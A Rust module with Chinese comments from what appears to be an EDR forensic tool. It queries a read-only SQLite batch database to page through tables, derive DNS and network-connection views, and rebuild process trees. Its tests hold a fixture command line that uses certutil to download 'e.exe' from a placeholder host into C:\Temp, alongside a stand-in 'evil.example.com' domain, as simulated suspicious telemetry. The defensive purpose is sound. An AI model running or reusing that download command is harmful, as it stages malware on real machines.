//! EDR 查询：表清单 / 通用分页 / 派生视图（DNS、网络连接）/ 进程链还原（父子边取 processes_create，标签经 processes→files/cmds 两跳）

use anyhow::{anyhow, Result};
use rusqlite::{Connection, OpenFlags};
use serde_json::{json, Value};
use std::path::Path;

use crate::services::proc_tree::{self, Node};

pub fn open_readonly(batch_dir: &Path) -> Result<Connection> {
    let conn = Connection::open_with_flags(
        batch_dir.join("edr.db"),
        OpenFlags::SQLITE_OPEN_READ_ONLY | OpenFlags::SQLITE_OPEN_NO_MUTEX,
    )
    .map_err(|e| anyhow!("打开批次库失败：{e}"))?;
    conn.execute_batch("PRAGMA query_only=ON; PRAGMA busy_timeout=10000;")?;
    Ok(conn)
}

fn quote_ident(s: &str) -> String {
    format!("\"{}\"", s.replace('"', "\"\""))
}

/// EDR c_time 为毫秒 epoch（TEXT 存储）→ 本地可读时间；空/非法回退原串
pub fn fmt_edr_time(v: &str) -> String {
    v.trim()
        .parse::<i64>()
        .ok()
        .and_then(chrono::DateTime::from_timestamp_millis)
        .map(|d| d.with_timezone(&chrono::Local).format("%Y-%m-%d %H:%M:%S").to_string())
        .unwrap_or_else(|| v.to_string())
}

pub fn tables(conn: &Connection) -> Result<Vec<Value>> {
    let mut stmt = conn.prepare(
        "SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%' ORDER BY name",
    )?;
    let names = stmt
        .query_map([], |r| r.get::<_, String>(0))?
        .collect::<Result<Vec<_>, _>>()?;
    let mut out = Vec::new();
    for n in names {
        let count: i64 = conn.query_row(&format!("SELECT COUNT(*) FROM {}", quote_ident(&n)), [], |r| r.get(0))?;
        out.push(json!({ "table": n, "rows": count }));
    }
    Ok(out)
}

fn text_cols(conn: &Connection, table: &str) -> Result<Vec<String>> {
    let mut stmt = conn.prepare(&format!("PRAGMA table_info({})", quote_ident(table)))?;
    let cols = stmt
        .query_map([], |r| r.get::<_, String>(1))?
        .collect::<Result<Vec<_>, _>>()?;
    Ok(cols)
}

/// 表存在性：老批次/未知结构批次据此降级（缺表不报错）
fn has_table(conn: &Connection, table: &str) -> bool {
    conn.query_row(
        "SELECT COUNT(*) FROM sqlite_master WHERE type='table' AND name=?1",
        [table],
        |r| r.get::<_, i64>(0),
    )
    .map(|n| n > 0)
    .unwrap_or(false)
}

/// 通用分页：任意表、任意列；q 命中任一文本列即返回（rowid 倒序）
pub fn get_log(conn: &Connection, table: &str, page: i64, per_page: i64, q: &str) -> Result<Value> {
    // GA-F5：表名白名单——只允许 sqlite_master 里的用户表（此前可探测 sqlite_master 等系统表）
    let valid: bool = conn
        .query_row(
            "SELECT COUNT(*) FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%' AND name=?1",
            [table],
            |r| r.get::<_, i64>(0),
        )
        .map(|n| n > 0)
        .unwrap_or(false);
    if !valid {
        return Err(anyhow!("表不存在：{table}"));
    }
    let cols = text_cols(conn, table)?;
    if cols.is_empty() {
        return Err(anyhow!("表不存在：{table}"));
    }
    let id = cols.iter().find(|c| c.as_str() == "id").cloned();
    let data_cols: Vec<&String> = cols.iter().filter(|c| *c != "id").collect();

    let where_sql = if q.is_empty() {
        String::new()
    } else {
        let conds: Vec<String> = data_cols
            .iter()
            .map(|c| format!("CAST({} AS TEXT) LIKE ? ESCAPE '\\'", quote_ident(c)))
            .collect();
        format!("WHERE {}", conds.join(" OR "))
    };
    let like = crate::services::fts::like_pattern(q);
    let total: i64 = if q.is_empty() {
        conn.query_row(&format!("SELECT COUNT(*) FROM {}", quote_ident(table)), [], |r| r.get(0))?
    } else {
        conn.query_row(
            &format!("SELECT COUNT(*) FROM {} {where_sql}", quote_ident(table)),
            rusqlite::params_from_iter(std::iter::repeat(&like).take(data_cols.len())),
            |r| r.get(0),
        )?
    };
    let select_list = data_cols
        .iter()
        .map(|c| quote_ident(c))
        .collect::<Vec<_>>()
        .join(",");
    let order = id.map(|_| "ORDER BY rowid DESC").unwrap_or("");
    let sql = format!(
        "SELECT {select_list} FROM {} {where_sql} {order} LIMIT ? OFFSET ?",
        quote_ident(table)
    );
    let mut stmt = conn.prepare(&sql)?;
    let mut params: Vec<Box<dyn rusqlite::types::ToSql>> = Vec::new();
    if !q.is_empty() {
        for _ in 0..data_cols.len() {
            params.push(Box::new(like.clone()));
        }
    }
    params.push(Box::new(per_page));
    params.push(Box::new((page - 1) * per_page));
    let rows: Vec<Value> = stmt
        .query_map(rusqlite::params_from_iter(params.iter().map(|p| p.as_ref())), |r| {
            let mut o = serde_json::Map::new();
            for (i, c) in data_cols.iter().enumerate() {
                let v: rusqlite::types::Value = r.get(i)?;
                o.insert(
                    c.to_string(),
                    match v {
                        rusqlite::types::Value::Null => Value::Null,
                        rusqlite::types::Value::Integer(n) => json!(n),
                        rusqlite::types::Value::Real(f) => json!(f),
                        rusqlite::types::Value::Text(s) => json!(s),
                        rusqlite::types::Value::Blob(b) => json!(String::from_utf8_lossy(&b)),
                    },
                );
            }
            Ok(Value::Object(o))
        })?
        .collect::<Result<_, _>>()?;
    Ok(json!({ "total": total, "columns": data_cols, "data": rows }))
}

/// 派生：DNS 请求记录（dns_operator ⋈ processes ⋈ files/cmds：src_hash 是**进程 hash**，
/// 路径/命令行须经 processes 两跳——p_path_hash→files.file、cmd_hash→cmds.cmd_line）
pub fn dns_records(conn: &Connection, page: i64, per_page: i64, q: &str) -> Result<Value> {
    dns_records_inner(conn, page, per_page, q, false)
}

pub fn dns_records_with_ids(conn: &Connection, page: i64, per_page: i64, q: &str) -> Result<Value> {
    dns_records_inner(conn, page, per_page, q, true)
}

fn dns_records_inner(conn: &Connection, page: i64, per_page: i64, q: &str, row_ids: bool) -> Result<Value> {
    let like = crate::services::fts::like_pattern(q);
    let base = "FROM dns_operator d
        LEFT JOIN processes p ON p.hash = d.src_hash
        LEFT JOIN files f ON f.hash = p.p_path_hash
        LEFT JOIN cmds c ON c.hash = p.cmd_hash";
    let where_sql = if q.is_empty() {
        String::new()
    } else {
        "WHERE d.name LIKE ? ESCAPE '\\' OR d.results LIKE ? ESCAPE '\\' OR IFNULL(f.file,'') LIKE ? ESCAPE '\\' OR IFNULL(c.cmd_line,'') LIKE ? ESCAPE '\\'".into()
    };
    let total: i64 = if q.is_empty() {
        conn.query_row(&format!("SELECT COUNT(*) {base}"), [], |r| r.get(0))?
    } else {
        conn.query_row(&format!("SELECT COUNT(*) {base} {where_sql}"), rusqlite::params_from_iter([&like, &like, &like, &like]), |r| r.get(0))?
    };
    let row_id = if row_ids { ", d.rowid" } else { "" };
    let mut stmt = conn.prepare(&format!(
        // CRS-07：主表列也包 IFNULL——EDR 库可空列上的 NULL 曾让 get::<String> 报错、整个视图不可用
        "SELECT IFNULL(d.c_time,''), IFNULL(d.src_hash,''), IFNULL(d.name,''), IFNULL(d.results,''), IFNULL(f.file,''), IFNULL(f.file_name,''), IFNULL(c.cmd_line,''){row_id} {base} {where_sql}
         ORDER BY d.rowid DESC LIMIT ? OFFSET ?"
    ))?;
    let mut params: Vec<Box<dyn rusqlite::types::ToSql>> = Vec::new();
    if !q.is_empty() {
        for _ in 0..4 {
            params.push(Box::new(like.clone()));
        }
    }
    params.push(Box::new(per_page));
    params.push(Box::new((page - 1) * per_page));
    let rows: Vec<Value> = stmt
        .query_map(rusqlite::params_from_iter(params.iter().map(|p| p.as_ref())), |r| {
            let mut row = json!({
                "time": fmt_edr_time(&r.get::<_, String>(0)?), "srcHash": r.get::<_, String>(1)?,
                "domain": r.get::<_, String>(2)?, "results": r.get::<_, String>(3)?,
                "procPath": r.get::<_, String>(4)?, "procName": r.get::<_, String>(5)?,
                "cmdLine": r.get::<_, String>(6)?,
            });
            if row_ids {
                row["rowId"] = json!(r.get::<_, i64>(7)?);
            }
            Ok(row)
        })?
        .collect::<Result<_, _>>()?;
    Ok(json!({ "total": total, "data": rows }))
}

/// 派生：网络连接记录（net_connect_operator ⋈ processes ⋈ files/cmds：src_hash 是**进程 hash**，
/// 同 dns_records 经 processes 两跳解进程路径与命令行）
pub fn net_connections(conn: &Connection, page: i64, per_page: i64, q: &str) -> Result<Value> {
    net_connections_inner(conn, page, per_page, q, false)
}

pub fn net_connections_with_ids(conn: &Connection, page: i64, per_page: i64, q: &str) -> Result<Value> {
    net_connections_inner(conn, page, per_page, q, true)
}

fn net_connections_inner(conn: &Connection, page: i64, per_page: i64, q: &str, row_ids: bool) -> Result<Value> {
    let like = crate::services::fts::like_pattern(q);
    let base = "FROM net_connect_operator n
        LEFT JOIN processes p ON p.hash = n.src_hash
        LEFT JOIN files f ON f.hash = p.p_path_hash
        LEFT JOIN cmds c ON c.hash = p.cmd_hash";
    let where_sql = if q.is_empty() {
        String::new()
    } else {
        "WHERE n.dst_ip LIKE ? ESCAPE '\\' OR n.src_ip LIKE ? ESCAPE '\\' OR IFNULL(f.file,'') LIKE ? ESCAPE '\\' OR IFNULL(c.cmd_line,'') LIKE ? ESCAPE '\\'".into()
    };
    let total: i64 = if q.is_empty() {
        conn.query_row(&format!("SELECT COUNT(*) {base}"), [], |r| r.get(0))?
    } else {
        conn.query_row(&format!("SELECT COUNT(*) {base} {where_sql}"), rusqlite::params_from_iter([&like, &like, &like, &like]), |r| r.get(0))?
    };
    let row_id = if row_ids { ", n.rowid" } else { "" };
    let mut stmt = conn.prepare(&format!(
        // CRS-07：同上，n.* 主表列 IFNULL 兜底
        "SELECT IFNULL(n.c_time,''), IFNULL(n.src_ip,''), IFNULL(n.src_port,''), IFNULL(n.dst_ip,''), IFNULL(n.dst_port,''), IFNULL(f.file,''), IFNULL(c.cmd_line,''){row_id} {base} {where_sql}
         ORDER BY n.rowid DESC LIMIT ? OFFSET ?"
    ))?;
    let mut params: Vec<Box<dyn rusqlite::types::ToSql>> = Vec::new();
    if !q.is_empty() {
        for _ in 0..4 {
            params.push(Box::new(like.clone()));
        }
    }
    params.push(Box::new(per_page));
    params.push(Box::new((page - 1) * per_page));
    let rows: Vec<Value> = stmt
        .query_map(rusqlite::params_from_iter(params.iter().map(|p| p.as_ref())), |r| {
            let mut row = json!({
                "time": fmt_edr_time(&r.get::<_, String>(0)?),
                "src": format!("{}:{}", r.get::<_, String>(1)?, r.get::<_, String>(2)?),
                "dst": format!("{}:{}", r.get::<_, String>(3)?, r.get::<_, String>(4)?),
                "procPath": r.get::<_, String>(5)?, "cmdLine": r.get::<_, String>(6)?,
            });
            if row_ids {
                row["rowId"] = json!(r.get::<_, i64>(7)?);
            }
            Ok(row)
        })?
        .collect::<Result<_, _>>()?;
    Ok(json!({ "total": total, "data": rows }))
}

/// 进程链还原：父子边取自 processes_create(des_hash=子, src_hash=父)——其键空间是 processes.hash。
/// p_path_hash 是进程镜像文件的 files.hash（真实库实测 p_path_hash→files 命中 3486/3487、→processes 命中 0），
/// 不是父进程指针，故不再用作父子边（此前真实批次退化为「全部孤根 + label=hash 前 12 位」）。
/// label：processes.hash → p_path_hash → files.file；缺则 processes.hash → cmd_hash → cmds.cmd_line；
/// 再缺才回退 hash 前 12 位。老批次无 processes_create 表时退化为全部孤根（不报错）。
pub fn process_tree(conn: &Connection) -> Result<Value> {
    process_tree_inner(conn, false)
}

pub fn process_tree_with_ids(conn: &Connection) -> Result<Value> {
    process_tree_inner(conn, true)
}

fn process_tree_inner(conn: &Connection, row_ids: bool) -> Result<Value> {
    if !has_table(conn, "processes") {
        return Err(anyhow!("批次内没有 processes 表数据（进程链需要 EDR 源表）"));
    }
    let pcols = text_cols(conn, "processes")?;
    let has = |c: &str| pcols.iter().any(|x| x.eq_ignore_ascii_case(c));
    // 导入后的关联键统一 TEXT；不要 CAST 索引列，否则大库退化为逐进程全表扫描。
    let mut joins = String::new();
    let mut path_expr = "''";
    if has("p_path_hash") && has_table(conn, "files") {
        joins.push_str(" LEFT JOIN files f ON f.hash = p.p_path_hash");
        path_expr = "IFNULL(f.file,'')";
    }
    let mut cmd_expr = "''";
    if has("cmd_hash") && has_table(conn, "cmds") {
        joins.push_str(" LEFT JOIN cmds c ON c.hash = p.cmd_hash");
        cmd_expr = "IFNULL(c.cmd_line,'')";
    }
    let pid_expr = if has("pid") { "IFNULL(CAST(p.pid AS TEXT),'')" } else { "''" };
    let time_expr = if has("proc_time") { "IFNULL(CAST(p.proc_time AS TEXT),'')" } else { "''" };
    let row_ids = row_ids && conn.prepare("SELECT _rowid_ FROM processes LIMIT 0").is_ok();
    let row_id = if row_ids { ", p._rowid_" } else { "" };
    let mut stmt = conn.prepare(&format!(
        "SELECT IFNULL(CAST(p.hash AS TEXT),''), {pid_expr}, {time_expr}, {path_expr}, {cmd_expr}{row_id}
         FROM processes p{joins}"
    ))?;
    let mut ids = std::collections::HashMap::new();
    let procs: Vec<ProcessTreeRow> = stmt
        .query_map([], |r| {
            let hash = r.get::<_, String>(0)?;
            if row_ids && !hash.is_empty() {
                let id = Some(r.get::<_, i64>(5)?);
                let unique = ids.entry(hash.clone()).or_insert(id);
                if *unique != id {
                    *unique = None;
                }
            }
            Ok((
                hash,
                r.get::<_, String>(1)?,
                r.get::<_, String>(2)?,
                r.get::<_, String>(3)?,
                r.get::<_, String>(4)?,
            ))
        })?
        .collect::<Result<_, _>>()?;
    if procs.is_empty() {
        return build_process_tree(procs, Vec::new());
    }
    let mut edges = Vec::new();
    // JSON 导出的行为表族走通用回退表名 gen_processes_create（列名一致）。
    if let Some(pc) = ["processes_create", "gen_processes_create"].iter().find(|t| has_table(conn, t)) {
        let pc_cols = text_cols(conn, pc)?;
        let need = |c: &str| pc_cols.iter().any(|x| x.eq_ignore_ascii_case(c));
        if need("des_hash") && need("src_hash") {
            let mut stmt = conn.prepare(&format!(
                "SELECT IFNULL(CAST(des_hash AS TEXT),''), IFNULL(CAST(src_hash AS TEXT),'') FROM \"{pc}\""
            ))?;
            edges = stmt
                .query_map([], |r| Ok((r.get::<_, String>(0)?, r.get::<_, String>(1)?)))?
                .collect::<Result<_, _>>()?;
        }
    }
    let mut tree = build_process_tree(procs, edges)?;
    if row_ids {
        for node in tree["nodes"].as_array_mut().into_iter().flatten() {
            if let Some(id) = node["meta"]["hash"].as_str().and_then(|hash| ids.get(hash)).copied().flatten() {
                node["rowId"] = json!(id);
            }
        }
    }
    Ok(tree)
}

/// Process hash, original PID, process time, image path, and command line.
pub type ProcessTreeRow = (String, String, String, String, String);

/// Build the shared EDR tree from ordered process rows and (child hash, parent hash) edges.
pub fn build_process_tree(procs: Vec<ProcessTreeRow>, edges: Vec<(String, String)>) -> Result<Value> {
    if procs.is_empty() {
        return Err(anyhow!("批次内没有 processes 表数据（进程链需要 EDR 源表）"));
    }
    // hash → 稳定数字 id（proc_tree 以 pid/ppid 组织）；同 hash 多条记录（多 PID）只建一个节点
    let mut id_of: std::collections::HashMap<String, usize> = std::collections::HashMap::new();
    let mut nodes: Vec<Node> = Vec::new();
    for (hash, pid, proc_time, file, cmd_line) in &procs {
        if id_of.contains_key(hash) {
            continue;
        }
        let label = if !file.is_empty() {
            file.clone()
        } else if !cmd_line.is_empty() {
            cmd_line.clone()
        } else {
            hash.chars().take(12).collect()
        };
        let id = nodes.len() + 1;
        id_of.insert(hash.clone(), id);
        let mut meta = json!({ "hash": hash, "procTime": proc_time, "pid": pid });
        // risk_of 优先读 meta.path，缺键才回退 label（命令行/hash 前缀不堪作路径判据）
        if !file.is_empty() {
            meta["path"] = json!(file);
        }
        nodes.push(Node {
            pid: id as i64,
            ppid: 0,
            label,
            meta,
            risk: 0,
            risk_note: String::new(),
            children: Vec::new(),
        });
    }

    for (child, parent) in edges {
        // 同子多父（进程被多次重放）时以首条有效记录为准。
        if let (Some(&me), Some(&pa)) = (id_of.get(&child), id_of.get(&parent)) {
            if me != pa && nodes[me - 1].ppid == 0 {
                nodes[me - 1].ppid = pa as i64;
            }
        }
    }

    let (forest, total) = proc_tree::build(nodes);
    let mut flat = Vec::with_capacity(total);
    for r in &forest {
        proc_tree::flatten(r, 0, &mut flat);
    }
    let risky = flat.iter().filter(|n| n["risk"].as_u64().unwrap_or(0) > 0).count();
    Ok(json!({ "total": total, "roots": forest.len(), "risky": risky, "nodes": flat }))
}

/// 供命令层校验批次目录
pub fn batch_dir(id: &str) -> Result<std::path::PathBuf> {
    let ok = !id.is_empty() && id.len() <= 64 && id.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-');
    if !ok {
        return Err(anyhow!("非法批次 ID"));
    }
    let dir = super::import::edr_dir().join(id);
    if !dir.is_dir() {
        return Err(anyhow!("批次不存在：{id}"));
    }
    Ok(dir)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn edr_read_does_not_create_missing_database() {
        let dir = std::env::temp_dir().join(uuid::Uuid::new_v4().to_string());
        let _guard_dir = crate::testutil::TempRoot::adopt(dir.clone());
        std::fs::create_dir(&dir).unwrap();
        let failed = open_readonly(&dir).is_err();
        let created = dir.join("edr.db").exists();
        std::fs::remove_dir_all(&dir).unwrap();
        assert!(failed);
        assert!(!created);
    }

    /// S4b：dns_operator/net_connect_operator 的 src_hash 是**进程 hash**（真实库实测 net 418/418、dns 1417/1417
    /// 命中 processes.hash，命中 files/cmds 均为 0）——派生视图必须经 processes 两跳：
    /// src_hash → processes.p_path_hash（→files.file/file_name）与 processes.cmd_hash（→cmds.cmd_line）。
    fn fixture() -> Connection {
        let conn = Connection::open_in_memory().unwrap();
        conn.execute_batch(
            r"CREATE TABLE processes (hash TEXT, p_path_hash TEXT, cmd_hash TEXT);
             CREATE TABLE files (hash TEXT, file TEXT, file_name TEXT);
             CREATE TABLE cmds (hash TEXT, cmd_line TEXT);
             CREATE TABLE dns_operator (src_hash TEXT, name TEXT, results TEXT, c_time TEXT);
             CREATE TABLE net_connect_operator (src_hash TEXT, dst_ip TEXT, dst_port TEXT, src_ip TEXT, src_port TEXT, proto TEXT, c_time TEXT);
             INSERT INTO processes VALUES ('p1', '-100', 'c1');
             INSERT INTO files VALUES ('-100', 'C:\Temp\x.exe', 'x.exe');
             INSERT INTO cmds VALUES ('c1', 'cmd.exe /c certutil -urlcache -f http://x/e.exe C:\Temp\x.exe');
             INSERT INTO dns_operator VALUES ('p1', 'evil.example.com', '1.2.3.4', '1793172649000');
             INSERT INTO net_connect_operator VALUES ('p1', '45.151.74.183', '443', '172.20.10.2', '50000', 'TCP', '1793172649986');",
        )
        .unwrap();
        conn
    }

    /// 派生 DNS / 网络连接视图：procPath/procName/cmdLine 必须非空（修复前按 files.hash=src_hash 直连 → 恒空），
    /// 且 q 过滤在 域名/IP/路径/命令行 四路仍可用。
    #[test]
    fn edr_dns_net_views_resolve_process_bridge() {
        let conn = fixture();

        let dns = dns_records(&conn, 1, 10, "").unwrap();
        assert_eq!(dns["total"], 1);
        let d = &dns["data"][0];
        assert_eq!(d["domain"], "evil.example.com");
        assert_eq!(d["procPath"], r"C:\Temp\x.exe", "src_hash→processes→p_path_hash 应解出进程路径：{d}");
        assert_eq!(d["procName"], "x.exe");
        assert!(
            d["cmdLine"].as_str().unwrap().contains("certutil"),
            "src_hash→processes→cmd_hash 应解出命令行：{d}"
        );
        assert_eq!(dns_records(&conn, 1, 10, "evil.example").unwrap()["total"], 1, "域名过滤");
        assert_eq!(dns_records(&conn, 1, 10, "1.2.3.4").unwrap()["total"], 1, "解析结果过滤");
        assert_eq!(dns_records(&conn, 1, 10, "x.exe").unwrap()["total"], 1, "路径过滤走 processes 两跳");
        assert_eq!(dns_records(&conn, 1, 10, "certutil").unwrap()["total"], 1, "命令行过滤走 cmd_hash");
        assert_eq!(dns_records(&conn, 1, 10, "not-there").unwrap()["total"], 0);

        let net = net_connections(&conn, 1, 10, "").unwrap();
        assert_eq!(net["total"], 1);
        let n = &net["data"][0];
        assert_eq!(n["dst"], "45.151.74.183:443");
        assert_eq!(n["procPath"], r"C:\Temp\x.exe", "net 同走 processes 两跳：{n}");
        assert!(n["cmdLine"].as_str().unwrap().contains("certutil"), "{n}");
        assert_eq!(net_connections(&conn, 1, 10, "45.151.74").unwrap()["total"], 1, "目标 IP 过滤");
        assert_eq!(net_connections(&conn, 1, 10, "x.exe").unwrap()["total"], 1, "路径过滤走 processes 两跳");
        assert_eq!(net_connections(&conn, 1, 10, "certutil").unwrap()["total"], 1, "命令行过滤走 cmd_hash");
        assert_eq!(net_connections(&conn, 1, 10, "not-there").unwrap()["total"], 0);
    }

    #[test]
    fn edr_tree_uses_generic_creation_edges_and_original_pid() {
        let conn = fixture();
        conn.execute_batch(
            "ALTER TABLE processes ADD COLUMN pid TEXT;
             UPDATE processes SET pid='910' WHERE hash='p1';
             INSERT INTO cmds VALUES ('other', 'fixture command');
             INSERT INTO processes VALUES ('child', NULL, 'other', '911'), ('orphan', NULL, NULL, NULL);
             CREATE TABLE gen_processes_create (DES_HASH TEXT, SRC_HASH TEXT);
             INSERT INTO gen_processes_create VALUES ('child', 'missing'), ('child', 'p1'), ('child', 'orphan');",
        ).unwrap();
        let tree = process_tree(&conn).unwrap();
        assert_eq!(tree["total"], 3);
        assert_eq!(tree["roots"], 2);
        let nodes = tree["nodes"].as_array().unwrap();
        let node = |hash: &str| nodes.iter().find(|node| node["meta"]["hash"] == hash).unwrap();
        assert_eq!(node("child")["ppid"], node("p1")["pid"]);
        assert_eq!(node("child")["meta"]["pid"], "911");
        assert_eq!(node("child")["label"], "fixture command");
        assert_eq!(node("orphan")["depth"], 0);
    }
}
